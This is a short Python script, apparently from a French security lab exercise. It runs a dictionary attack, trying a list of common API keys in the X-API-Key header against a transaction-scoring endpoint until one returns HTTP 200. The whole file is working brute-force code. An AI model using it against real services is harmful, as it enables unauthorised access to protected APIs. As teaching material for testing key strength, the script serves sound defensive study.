"""Attaque par dictionnaire : essaie des cles d'API courantes."""
import sys
import requests
# 127.0.0.1 : sous Windows, 'localhost' essaie d'abord IPv6 et ajoute 2 s par requete
URL = sys.argv[1].replace("localhost", "127.0.0.1")
CORPS = {"montant": 1800, "anciennete": 30, "freq_24h": 4, "nuit": 1}
DICTIONNAIRE = ["", "test", "1234", "123456", "azerty", "password", "secret",
                "api", "apikey", "cle", "admin", "root", "changeme", "cle-tp-2026"]
for n, cle in enumerate(DICTIONNAIRE, start=1):
    r = requests.post(URL, json=CORPS, headers={"X-API-Key": cle},
                      timeout=5, verify="certs/client.pem")
    print(f"essai {n:2d} cle={cle!r:14} -> {r.status_code}")
    if r.status_code == 200:
        print(f"CLE TROUVEE en {n} essais : {cle!r}")
        break
else:
    print(f"echec : aucune des {n} cles n'a fonctionne")
